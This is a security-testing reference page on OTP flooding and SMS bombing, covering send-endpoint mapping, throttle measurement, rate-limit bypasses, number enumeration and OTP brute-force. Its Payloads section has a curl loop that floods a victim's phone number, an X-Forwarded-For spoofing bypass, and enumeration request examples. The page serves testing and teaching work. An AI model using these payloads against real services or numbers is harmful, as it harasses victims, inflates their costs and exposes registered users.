# OTP Flooding / SMS Bombing

> Repeatedly triggering OTP sends (SMS/email/call) to exhaust a victim's messaging quota, inflate phone bills, or flood them; and unthrottled send endpoints abused for spam. OWASP rate-limiting class.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
    * [Map the Send Endpoint](#map-the-send-endpoint)
    * [Establish the Flood Baseline](#establish-the-flood-baseline)
    * [Measure Impact](#measure-impact)
    * [Probe Throttle Bypasses](#probe-throttle-bypasses)
    * [Enumeration Oracle](#enumeration-oracle)
    * [OTP Brute-Force Resilience](#otp-brute-force-resilience)
* [Payloads](#payloads)
* [Labs](#labs)
* [References](#references)

## Tools

* [Burp Suite - Intruder](https://portswigger.net/burp) - Sequenced OTP send flood + bypass headers
* [curl](https://curl.se) - Scripted send loops

## Methodology

### Map the Send Endpoint

Find every place an OTP can be triggered: signup, login (2FA), password reset, phone change, device add, transfer.

```
POST /api/v1/auth/otp/send  (or send_code, request_code, verify)
Parameter: phone, mobile, phone_number, email, mobile_number
```

### Establish the Flood Baseline

Fire the send endpoint N times rapidly with the SAME number (use one you control). Track: cooldown per account? per IP? CAPTCHA after K attempts? total daily cap? exponential backoff?

### Measure Impact

* Volume: 50+ messages/minute?
* Duration: does the throttle reset (per hour) allowing sustained flooding?
* Cost asymmetry: international SMS / premium numbers make the vendor pay too.

### Probe Throttle Bypasses

Rotate IP, add params, HTTP headers, parallel connections, IPv6, distinct-but-related accounts, session regeneration. See bypass table in the hunting skill.

### Enumeration Oracle

Different responses for registered vs unregistered numbers convert the flooding endpoint into a phone-number enumerator.

### OTP Brute-Force Resilience

If codes are 6-digit and `verify` allows many attempts, brute-force is possible — pair with rate-limit analysis on `verify`/`confirm` endpoints.

## Payloads

```bash
# Flood: single account, sequential requests
for i in $(seq 1 30); do
  curl -s -X POST https://target.com/api/v1/auth/otp/send \
    -H 'Content-Type: application/json' \
    -d '{"phone":"<victim-number>"}'
done

# Add throttling-bypass headers (rotate per request)
curl -s -X POST https://target.com/api/v1/auth/otp/send \
  -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 10.0.0.<i>' \
  -d '{"phone":"<victim-number>"}'
```

```
# Oracle check: registered vs not (diff responses)
POST /api/v1/auth/otp/send  {"phone":"<known-number>"}   -> 200 {"status":"sent"}
POST /api/v1/auth/otp/send  {"phone":"<random-number>"}  -> 404 / "not found"  (oracle exists)
```

## Labs

* [PortSwigger - Authentication / rate-limit labs](https://portswigger.net/web-security/authentication)
* [HackTheBox - Web Challenges](https://www.hackthebox.com)

## References

* [OWASP ASVS - V2 Authentication (rate limiting)](https://owasp.org/www-project-application-security-verification-standard/)
* [PortSwigger Research - SMS/OTP attacks](https://portswigger.net/research)
